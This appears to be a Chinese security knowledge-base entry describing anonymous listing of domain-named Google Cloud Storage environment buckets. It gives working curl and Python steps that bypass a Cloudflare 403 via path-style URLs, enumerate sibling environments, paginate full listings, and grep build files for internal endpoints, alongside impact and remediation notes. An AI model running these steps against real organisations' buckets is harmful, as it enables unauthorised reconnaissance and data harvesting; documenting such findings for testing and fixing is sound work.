# 域名型 GCS「环境根桶」匿名 ListBucket —— `<env>.<root-domain>` 的 dev/tst SPA 构建产物

## 摘要
组织根域下常有一批**以环境名直接命名**的域名型 GCS 桶：`tst.<root-domain>`、`hl.<root-domain>`、
`dev.<root-domain>`、`stg.<root-domain>`、`prd.<root-domain>`。
域名型桶的**桶名 = 完整 host**，所以桶名可直接由 host 拼出，不用去前端 code 里翻。

这类桶的 ACL 常见配置是 `allUsers` 持有 `storage.objects.list`（部分连 `get` 一起开）：

- 域名侧（`https://tst.<root-domain>/`）挂在 Cloudflare 后面，被 WAF 规则**统一**打成 403（4551B
  `Attention Required! | Cloudflare`），单看前台会误判成「桶私有」；
- 走 `https://storage.googleapis.com/<bucket>/` 的 **path-style** 入口，该域名不在 CF 规则内，
  请求直达桶 IAM 判定，零凭据 200 返回 `<ListBucketResult>`；
- 于是可匿名枚举国家前缀（AO/ BJ/ … NG/）下的 dev/tst **SPA 构建产物**：
  `<CC>/desktop/<chunk>.<hash>.esm.js`、`<CC>/mobile/*`。

传输层手法（CF 403 → path-style 绕过、XML v1 分页、写权限否定、阴性对照）与本库条目
**1567**（`cms-ui-data-dev1/dev2`，staging CMS 桶）和 **1620**（`cms-ui-data-hl`，19 国 CMS 数据）
同源，直接用那两条的脚本即可，本条只补充**桶命名类别**与**键布局**差异。

| 类别 | 桶名形态 | 典型键布局 | 内容 |
|---|---|---|---|
| CMS 数据桶 | `<sys>-<env>.<root-domain>`（如 `cms-ui-data-prd/-hl/-dev1`） | `<CC>/<业务类型>[/<id>]/desktop\|mobile/<lang>` | 品牌/支付/促销/布局 JSON |
| **环境根桶（本条）** | `<env>.<root-domain>`（如 `tst.`、`hl.`） | `<CC>/desktop/<chunk>.<hash>.esm.js` | SPA 打包产物（JS/CSS chunk） |

两者互相独立地开放，**同一 zone 两套命名都要试**。

## 入口
```
https://tst.<root-domain>/                          # 前台，CF 403（4551B）
https://storage.googleapis.com/tst.<root-domain>/    # 绕过入口，200 ListBucket
https://storage.googleapis.com/hl.<root-domain>/     # 同族第二个环境根桶，同构
```
桶名来源（三档，本条走第 ② 档最省事）：
1. SPA 主 bundle 里 `storage.googleapis.com/<bucket>`、`<bucket>.storage.googleapis.com`；
2. **直接由 host 推**：域名型桶名 = 完整 host，枚举 `<env>.<root-domain>` 即可；
3. 证书透明度日志（crt.sh）/ 被动 DNS 里出现过的 `*.` 前缀。

## 前置条件
- 零 Cookie / 零 Authorization / 零签名，全程只读 GET（不做 PUT/DELETE 探写）。
- 能访问 443；本机有系统代理时一律 `--noproxy '*'` 直连，mitm 会改写/截断 XML 污染判定。
- 桶 ACL 授予 `allUsers storage.objects.list`。

## 步骤

### 1) 前台基线（只作对照，不要据此判死）
```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' 'https://tst.<root-domain>/'
# 403 4551   server: cloudflare   <title>Attention Required! | Cloudflare</title>
```

### 2) path-style 直连（一发定性 / ListBucket）
```bash
curl -s --noproxy '*' -D - 'https://storage.googleapis.com/tst.<root-domain>/?delimiter=/&max-keys=20'
```
```xml
HTTP 200   content-type: application/xml   732 bytes
<?xml version='1.0' encoding='UTF-8'?>
<ListBucketResult xmlns='http://doc.s3.amazonaws.com/2006-03-01'>
  <Name>tst.<root-domain></Name>
  <NextMarker>NG/</NextMarker>
  <IsTruncated>true</IsTruncated>
  <CommonPrefixes><Prefix>AO/</Prefix></CommonPrefixes>
  <CommonPrefixes><Prefix>BJ/</Prefix></CommonPrefixes>
  … 20 个国家前缀 …
  <CommonPrefixes><Prefix>NG/</Prefix></CommonPrefixes>
</ListBucketResult>
```
`delimiter=/` + `max-keys=20` 时单个前缀就占一个 `<CommonPrefixes>`，`<NextMarker>` 直接给下一页起点。

### 3) 确认桶里不是空目录（看键布局）
```bash
curl -s --noproxy '*' 'https://storage.googleapis.com/tst.<root-domain>/?max-keys=1'
# <NextMarker>AO/desktop/1043.3dcc4b3738c801a1.esm.js</NextMarker>
```
键布局即 `<CC>/desktop/<chunk>.<contenthash>.esm.js`（前端 webpack 分包）；mobile 端同构。

### 4) 同族环境一把梭
```bash
ROOT='<root-domain>'
for b in tst hl dev dev1 dev2 stg staging sit uat prd; do
  printf '%-8s ' "$b"
  curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
       "https://storage.googleapis.com/$b.$ROOT/?max-keys=1"
done
```
200 的即匿名可列；`404 NoSuchBucket` = 桶不存在；`403 AccessDenied` = 桶存在但 list 关闭
（此时可仍尝试已知键直读，确认 get 是否单独开放）。

### 5) 按国家前缀翻页拉全量（XML v1 语义）
```python
import urllib.request, re, urllib.parse
H = 'https://storage.googleapis.com/tst.<root-domain>/'
marker, n = '', 0
while True:
    q = {'max-keys': '1000'}
    if marker: q['marker'] = marker
    d = urllib.request.urlopen(urllib.request.Request(
        H + '?' + urllib.parse.urlencode(q),
        headers={'User-Agent': 'Mozilla/5.0'}), timeout=30).read().decode('utf-8', 'replace')
    ks = re.findall(r'<Key>([^<]+)</Key>', d); n += len(ks)
    m = re.search(r'<NextMarker>([^<]+)</NextMarker>', d)
    if '<IsTruncated>true' not in d or not m: break
    marker = urllib.parse.quote(m.group(1), safe='')
print('total', n)
```
只想要清单：`curl -s --noproxy '*' ".../?delimiter=/" | grep -o '<Prefix>[^<]*'`。

### 6) 阴性对照（必做）
```bash
curl -s --noproxy '*' 'https://storage.googleapis.com/zzq-nonexist-9f3a77/?max-keys=1'
# 404 <Code>NoSuchBucket</Code>   ← 证明前面的 200 不是 catch-all / 伪造
```
再补一发不存在的对象键，应 `404 <Code>NoSuchKey</Code>`。

### 7) 后续利用（构建产物是最佳跳板）
把 `.esm.js` 拉下来 grep：
```bash
grep -oE 'https://storage\.googleapis\.com/[a-z0-9._-]+' *.esm.js | sort -u
grep -oE '"?(apiBase|cmsApiEndpoint|environment|sentryDsn|recaptcha[A-Za-z]*)":\s*"[^"]*"' *.esm.js | sort -u
```
- 反查出同 zone 的 **CMS 数据桶**（`<sys>-<env>.<root-domain>`）与后端 API 域名；
- dev/tst 构建产物里常残留测试环境开关、内部包名、未公开品牌/国家站映射，可继续扩散到姊妹域；
- 构建 chunk 的 hash 也是判断版本/是否更新过的依据（对比 prd 桶同路径键）。

## 判据
| 观察 | 判定 |
|---|---|
| 前台 403 + 4551B CF 页，`storage.googleapis.com/<bucket>/?delimiter=/` 200 + `<ListBucketResult>` + 真实 `<NextMarker>` | 匿名 ListBucket 成立 |
| `?max-keys=1` 的 `<NextMarker>` 是 `<CC>/desktop/<chunk>.<hash>.esm.js` | 桶内为 SPA 构建产物，非业务数据 |
| 同族 `<env>.<root>` 多个前缀 200 且 `<Name>` 与请求 host 一致 | 缺陷是环境级默认配置，不是单点漏配 |
| 随机桶名 404 `NoSuchBucket` | 排除全 200 假象 |
| `403 AccessDenied`（list）但已知键 GET 200 | list 关、read 开 → 走已知键直读 |
| 返回站点 HTML 首页 | 该 host 只是 CDN 回落，不是桶前端 |

## 常见失败原因
1. **只测域名侧**：CF 的 403 与桶私有在响应上无法区分，必须换 path-style 入口再判。
2. **走系统代理**：XML 被改写/截断、`size_download` 异常 → 一律 `--noproxy '*'` 复测。
3. **只试 CMS 桶命名**（`cms-ui-data-*`）：漏掉 `<env>.<root-domain>` 这一套；两边都要扫。
4. **用了 `?list-type=2` + `continuation-token`**：该桶是 XML v1 语义，用 `prefix=` / `delimiter=` / `marker=`，翻页看 `NextMarker`。
5. **CF 边缘缓存**：`cache-control: max-age=10`，短时间重复翻页拿同一页 → 带随机 query 或等 10s。
6. **把 `<env>` 猜成单字母**：`tst` / `hl` / `stg` / `sit` / `uat` 都要试，`hl`（headless/白标）这种缩写最容易漏。

## 影响
- dev/tst 环境的完整前端构建产物可匿名枚举与下载：国家/品牌矩阵、分包结构、内部 API 端点、功能开关痕迹；
- 构建产物是**情报跳板**（不是直接凭据泄露）：可反查 CMS 数据桶与后端接口，撑开同 zone 的后续测试面；
- 只读、无凭据、无用户数据 → 定级 low。

## 修复
- 桶 IAM 移除 `allUsers` 的 `storage.objects.list`（dev/tst 桶常被遗忘，与 prd 同权是常见根因）；
- 需要公网分发就上私有桶 + CDN 签名 URL，关掉根列举；
- Cloudflare 拦截不算访问控制，权限必须在桶 IAM 层收口。